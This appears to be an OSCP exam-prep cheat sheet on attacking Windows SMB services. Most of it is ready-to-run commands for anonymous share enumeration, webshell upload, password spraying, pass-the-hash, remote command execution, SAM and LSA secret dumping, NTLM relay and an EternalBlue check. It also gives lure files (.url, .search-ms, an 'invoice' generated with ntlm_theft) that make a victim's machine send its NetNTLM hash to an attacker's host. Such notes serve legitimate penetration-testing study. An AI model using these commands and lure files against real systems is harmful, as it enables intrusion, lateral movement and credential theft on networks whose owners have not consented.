# SMB Attacks

## Overview

| # | Attack | Needs | Result |
|---|--------|-------|--------|
| 1 | Anonymous access (null session) | nothing | shares, users, files |
| 2 | Readable share → credentials | nothing | creds, hashes, configs |
| 3 | Writable share → webshell | nothing or low-priv creds | code execution |
| 4 | Password spraying | user list | valid creds |
| 5 | Pass the Hash | NTLM hash | auth without password |
| 6 | Remote command execution | admin creds or hash | shell |
| 7 | SAM dump | admin creds or hash | local hashes |
| 8 | Forced authentication / NTLM relay | network position, writable share or delivered file | NetNTLM hash or relay |
| 9 | MS17-010 (EternalBlue) | vulnerable version | SYSTEM |

## 1. Anonymous access (null session)

No credentials needed. List shares, read files, enumerate users.

```shell
smbclient -N -L //<ip>
smbmap -H <ip>
rpcclient -U "" <ip>
rpcclient -U'%' <ip>                       # alternative null session syntax
nxc smb <ip> -u '' -p '' --shares --users
enum4linux <ip> -a                         # legacy Perl version
enum4linux-ng <ip> -A -C                   # users, groups, shares, policy + share contents
```

> `rpcclient` commands: `enumdomusers`, `enumdomgroups`, `queryuser <RID>`, `netshareenumall`. See [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/Tools/rpcclient|rpcclient]].

## 2. Readable share → credentials

The most common foothold: a share contains configs, backups, scripts or password files.

```shell
smbclient -N //<ip>/<share>
smb: \> ls
smb: \> get <file>
```

```shell
smbmap -H <ip> -r <share>                          # recursive listing
smbmap -H <ip> --download "<share>\<file>"
nxc smb <ip> -u '' -p '' -M spider_plus            # download every readable file
```

> Then read what you downloaded — `strings -e l` on every `.exe`, plus the `.config` next to it. A helpdesk tool or deployment script often carries the service account in clear: [[OSCP/TTP/🧩 Pre-exploitation/Binary Inspection/Binary Inspection|Binary Inspection]].

## 3. Writable share → webshell or payload

If the share maps to a web root or a startup folder, upload a shell.

```shell
smbclient //<ip>/<share> -U <user>
smb: \> put shell.aspx
```

```shell
smbmap -H <ip> -u <user> -p <pass> --upload shell.aspx "<share>\shell.aspx"
nxc smb <ip> -u <user> -p <pass> --put-file shell.aspx "\\<share>\shell.aspx"
```

## 4. Password spraying

One password against many users, or many hosts. Watch for lockout policy.

```shell
nxc smb <ip> -u <user.list> -p '<password>' --continue-on-success
nxc smb <ip> -u <user.list> -p '<password>' --local-auth   # non-domain host
nxc smb <ip> -u <user.list> -p '<password>' --no-bruteforce # user1:pass1, user2:pass2
```

> Check `--pass-pol` first. Full note: [[Password Spraying|Password Spraying]].

## 5. Pass the Hash

```shell
nxc smb <ip> -u <user> -H <nthash>
impacket-wmiexec -hashes :<nthash> <domain>/<user>@<ip>
impacket-psexec -hashes :<nthash> <domain>/<user>@<ip>
smbmap -H <ip> -u <user> --hash <nthash>
```

> Full note: [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass the Hash\|Pass the Hash]].

## 6. Remote command execution (admin creds)

```shell
impacket-psexec <domain>/<user>:<pass>@<ip>     # RemComSvc
impacket-smbexec <domain>/<user>:<pass>@<ip>    # no writable share needed
impacket-atexec <domain>/<user>:<pass>@<ip> "whoami"
impacket-wmiexec <domain>/<user>:<pass>@<ip>
```

```shell
nxc smb <ip> -u <user> -p <pass> -x "whoami" --exec-method smbexec
nxc smb <ip> -u <user> -p <pass> -X "whoami" --exec-method smbexec   # PowerShell
nxc smb <ip> -u <user> -H <nthash> -x "whoami"                       # with hash
nxc smb <ip>/<CIDR> -u <user> -p <pass> --loggedon-users             # who is logged on, whole range
```

> Metasploit has a Ruby implementation: `exploit/windows/smb/psexec`.

> Full note: [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/Attacks/SMB Remote Execution|SMB Remote Execution]].

## 7. SAM dump

```shell
nxc smb <ip> -u administrator -p '<password>' --sam
impacket-secretsdump <domain>/<user>:<pass>@<ip>
```

```shell
nxc smb <ip> -u administrator -H <nthash> --sam
nxc smb <ip> -u administrator -p '<password>' --lsa    # LSA secrets
```

> Domain-wide dump (`--ntds`, DCSync, NTDS.dit) is an AD technique, not SMB: see [[DCSync|DCSync]] and [[OSCP/TTP/🗄️ Active Directory/Credential Access/Shadow Copies|Shadow Copies]].

## 8. Forced authentication (Responder)

A host is made to authenticate to **us** instead of the real server. We capture the NetNTLM hash, or relay it to another host.

**Phase 1 — Capture (Responder)**

Responder runs an SMB server and waits. The authentication comes either from a host where you have code execution, or from the victim's own machine through a delivered file (URI attack).

```shell
sudo responder -I <interface> -v
```

*Trigger A — from a host you control:*

```cmd
dir \\<your-ip>\share
```

> The share does not need to exist: the connection attempt is enough. The hash lands in `/usr/share/responder/logs/`.

*Trigger B — URI attack, from the victim's machine:*

Deliver a file that contains a UNC path. Explorer resolves it and authenticates to you. No code execution needed: a double-click is enough, and for `.scf` even just listing the folder.

| File | Trigger | Notes |
| --- | --- | --- |
| `.url` | `IconFile` / `URL` points to `\\<your-ip>\share` | Explorer fetches the icon → auth |
| `.search-ms` | opens a search window over a remote location | most reliable, one double-click |
| `.library-ms` | opens a remote folder as a library | see [[OSCP/TTP/🧩 Pre-exploitation/Client-side Attacks/Abusing Windows Library Files\|Abusing Windows Library Files]] |
| `.lnk` | icon location on a UNC path | also the payload carrier in the library attack |
| `.scf` | dropped in a share the victim browses | auth when the folder is listed |
| `.docx` / `.xlsx` | external template, image or OLE link | auth when the document opens |

`.url`:

```ini
[InternetShortcut]
URL=file://<your-ip>/share
IconIndex=0
IconFile=\\<your-ip>\share\icon.ico
```

`.search-ms`:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<searchConnectorDescription xmlns="http://schemas.microsoft.com/windows/2009/searchConnector">
  <description>Microsoft Outlook</description>
  <isSupported>false</isSupported>
  <simpleLocation>
    <url>\\<your-ip>\share</url>
  </simpleLocation>
</searchConnectorDescription>
```

Or as a single URI, no file at all (paste in Explorer or send as a link):

```text
search-ms:query=test&crumb=location:\\<your-ip>\share&displayname=Test
```

Generate every variant at once:

```shell
python3 ntlm_theft.py -g all -s <your-ip> -f invoice
```

> WebDAV variant: `\\<your-ip>@80\DavWWWRoot\share` or `http://<your-ip>/`. It uses the WebClient service on 80/443, so it still works when outbound SMB is filtered.

> The victim needs no privileges: any authenticated user leaks their own NetNTLM hash. Signing is irrelevant here — it only matters for the relay in Phase 3.

**Phase 2 — Crack or relay**

- Crack offline: `hashcat -m 5600 hash.txt rockyou.txt` (NetNTLMv2).
- Or relay it live to a host that accepts it (see Phase 3).

**Phase 3 — Relay (NTLM relay)**

Instead of cracking, forward the authentication to another machine where the account is admin. Requires SMB signing **off** on the target.

```shell
nxc smb <ip> -u '' -p '' --gen-relay-list <targets.txt>   # hosts without signing
impacket-ntlmrelayx -tf <targets.txt> -smb2support
```

> Start the relay before the trigger. Full note: [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/NTLM Relay|NTLM Relay]].

## 9. MS17-010 (EternalBlue)

Only if the version says so — not the OSCP+ default.

```shell
nmap <ip> -p 445 --script smb-vuln-ms17-010
```

## Related

- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/SMB|SMB]] — main note
- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/Tools/NetExec|NetExec (nxc)]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Tools/Responder|Responder]] — capture side
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/NTLM Relay|NTLM Relay]] — relay side
- [[OSCP/TTP/🧩 Pre-exploitation/Client-side Attacks/Abusing Windows Library Files|Abusing Windows Library Files]] — `.library-ms` + WebDAV delivery
